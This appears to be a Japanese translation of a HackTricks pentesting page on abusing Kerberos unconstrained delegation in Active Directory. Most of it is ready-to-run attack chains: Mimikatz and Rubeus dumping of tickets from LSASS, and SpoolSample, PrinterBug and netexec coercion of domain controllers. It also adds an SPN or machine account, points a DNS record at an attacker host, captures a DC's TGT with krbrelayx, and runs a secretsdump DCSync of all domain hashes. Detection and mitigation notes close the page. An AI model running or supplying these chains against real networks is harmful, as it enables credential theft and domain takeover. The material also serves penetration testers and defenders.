# <span class="translation-source-anchor" id="unconstrained-delegation"></span>制約のない委任

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>制約なしの委任

これは、ドメイン管理者がドメイン内の任意の**コンピューター**に設定できる機能です。その後、**ユーザーがログインする**たびに、そのユーザーの**TGTのコピー**がDCから提供されるTGS内に**送信され**、**LSASSのメモリに保存されます**。したがって、そのコンピューターで管理者権限を持っていれば、**チケットをダンプしてユーザーになりすます**ことで、任意のコンピューターにアクセスできます。

そのため、「制約なしの委任」機能が有効になっているコンピューターにドメイン管理者がログインし、そのコンピューターでローカル管理者権限を持っていれば、チケットをダンプしてドメイン管理者になりすまし、ドメイン内のどこへでもアクセスできます（ドメイン権限の昇格）。

[userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>)属性に[ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)が含まれているかを確認すれば、**この属性を持つコンピューターオブジェクトを見つけられます**。これは、LDAPフィルター「(userAccountControl:1.2.840.113556.1.4.803:=524288)」を使って実行できます。powerviewでは次のように行います。

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

**Mimikatz**または[**Pass the Ticket**](pass-the-ticket.md)用の **Rubeus**を使用して、Administrator（または被害ユーザー）のチケットをメモリに読み込みます。\
詳細情報: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**ired.teamの制約なしの委任に関する詳細情報。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**認証の強制**

攻撃者が **「制約なしの委任」が許可されたコンピューターを侵害**できれば、**プリントサーバー**を**だまして**、そのコンピューターに**自動的にログイン**させ、サーバーのメモリに**TGTを保存**させることができます。\
その後、攻撃者は**チケットを渡す攻撃を行い、** プリントサーバーのコンピューターアカウントになりすますことができます。

プリントサーバーを任意のコンピューターにログインさせるには、[**SpoolSample**](https://github.com/leechristensen/SpoolSample)を使用できます。

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

TGTがドメインコントローラーのものであれば、[**DCSync攻撃**](acl-persistence-abuse/index.html#dcsync)を実行して、DCからすべてのハッシュを取得できます。\
[**この攻撃の詳細はired.teamをご覧ください。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

こちらでは、**認証を強制する**その他の方法を紹介します。


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

被害者に制約なしの委任が設定されたホストに対して**Kerberos**認証を行わせる、その他の強制手段でも有効です。最新の環境では、到達可能なRPCインターフェースに応じて、従来のPrinterBugの手法を**PetitPotam**、**DFSCoerce**、**ShadowCoerce**、**MS-EVEN**、または**WebClient/WebDAV**ベースの強制手法に置き換えることがよくあります。

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>制約なしの委任が設定されたユーザー／サービスアカウントの悪用

制約なしの委任は**コンピューターオブジェクトに限定されません**。**ユーザー／サービスアカウント**にも`TRUSTED_FOR_DELEGATION`を設定できます。この場合、実際に必要なのは、そのアカウントが**自身が所有するSPN**に対するKerberosサービスチケットを受け取ることです。

よく見られる攻撃手法は、次の2つです:

1. 非制約委任が設定された**ユーザーアカウント**のパスワード／ハッシュを侵害し、その同じアカウントに**SPNを追加**します。
2. そのアカウントにすでに1つ以上のSPNが設定されているものの、そのうち1つが**古い／廃止済みのホスト名**を指している場合は、不足している**DNS Aレコード**を再作成するだけで、SPNの設定を変更せずに認証フローを乗っ取れます。<sup>[[8]](#references)</sup>

Linuxでの最小限の手順:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- 非制約委任が設定されたプリンシパルが**サービスアカウント**で、ドメイン参加済みホスト上でコードを実行できず、その認証情報だけを持っている場合に特に有用です。
- 対象ユーザーに**古いSPN**がすでに設定されている場合は、対応する**DNSレコード**を再作成するほうが、ADに新しいSPNを書き込むよりも目立ちにくい可能性があります。
- 近年のLinux中心の攻撃手法では、`addspn.py`、`dnstool.py`、`krbrelayx.py`と、認証を強制する手段を1つ使います。この手順を完了するのに、Windowsホストに触れる必要はありません。

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>攻撃者が作成したコンピューターを使った非制約委任の悪用

近年のドメインでは、多くの場合`MachineAccountQuota > 0`（既定値は10）が設定されており、認証済みのプリンシパルなら誰でも最大N個のコンピューターオブジェクトを作成できます。さらに、`SeEnableDelegationPrivilege`トークン特権（または同等の権限）があれば、新しく作成したコンピューターを非制約委任の信頼対象に設定し、特権システムからの受信TGTを取得できます。<sup>[[1]](#references)</sup>

大まかな流れ:

1) 自分が制御できるコンピューターを作成する

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) 偽のホスト名をドメイン内で名前解決できるようにする

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) 攻撃者が制御するコンピューターで非制約委任を有効にする

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

この手法が有効な理由: 非制約委任では、委任が有効なコンピューター上のLSAが、受信したTGTをキャッシュします。DCまたは特権サーバーに偽のホストへの認証を強制すると、そのコンピューターのTGTが保存され、エクスポートできます。

4) krbrelayxをエクスポートモードで起動し、Kerberos関連のデータを準備する

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) DC／サーバーから偽のホストへの認証を強制する

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

コンピューターが認証すると、krbrelayxはccacheファイルを保存します。例:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) 取得したDCのコンピューターTGTを使ってDCSyncを実行する

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

注意事項と要件:

- `MachineAccountQuota > 0`により、非特権ユーザーでもコンピューターを作成できます。設定されていない場合は、明示的な権限が必要です。
- コンピューターに`TRUSTED_FOR_DELEGATION`を設定するには、`SeEnableDelegationPrivilege`（またはドメイン管理者権限）が必要です。
- DCがFQDNで偽のホストに接続できるよう、名前解決（DNS Aレコード）を設定してください。
- 認証の強制には、有効な手段（PrinterBug/MS-RPRN、EFSRPC/PetitPotam、DFSCoerce、MS-EVENなど）が必要です。可能であれば、DCでこれらを無効にしてください。
- 被害者アカウントに **「アカウントは機密扱いであり、委任できない」** のマークが付いているか、**Protected Users**のメンバーである場合、転送されたTGTはサービスチケットに含まれないため、この攻撃チェーンでは再利用可能なTGTを取得できません。<sup>[[9]](#references)</sup>
- 認証を行うクライアント／サーバーで**Credential Guard**が有効になっていると、Windowsは**Kerberosの非制約付き委任**をブロックするため、オペレーターの視点では、本来有効な強制認証経路が失敗することがあります。

検知と強化のアイデア：

- UACで`TRUSTED_FOR_DELEGATION`が設定された場合、イベントID 4741（コンピューターアカウントの作成）および4742／4738（コンピューター／ユーザーアカウントの変更）を検知してアラートを出します。
- ドメインゾーンで通常とは異なるDNS Aレコードの追加を監視します。
- 予期しないホストからの4768／4769や、DC以外のホストに対するDC認証の急増を監視します。
- `SeEnableDelegationPrivilege`を必要最小限の範囲に制限し、可能であれば`MachineAccountQuota=0`を設定して、DC上のPrint Spoolerを無効にします。LDAP署名とチャネルバインディングを適用します。

### <span class="translation-source-anchor" id="mitigation"></span>緩和策

- DA／管理者によるログインを特定のサービスに制限する
- 特権アカウントに「アカウントは機密扱いであり、委任できない」を設定します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HTB: Delegate — SYSVOLの認証情報 → 標的型Kerberoast → 非制約付き委任 → DCSyncによるDA取得](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – 非制限付き委任によるドメイン侵害](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec（CMEフォーク）](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Active Directoryにおける非制約付き委任](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Protected Usersセキュリティグループ](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – DCのプリントサーバーとKerberos委任を介したドメイン侵害](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
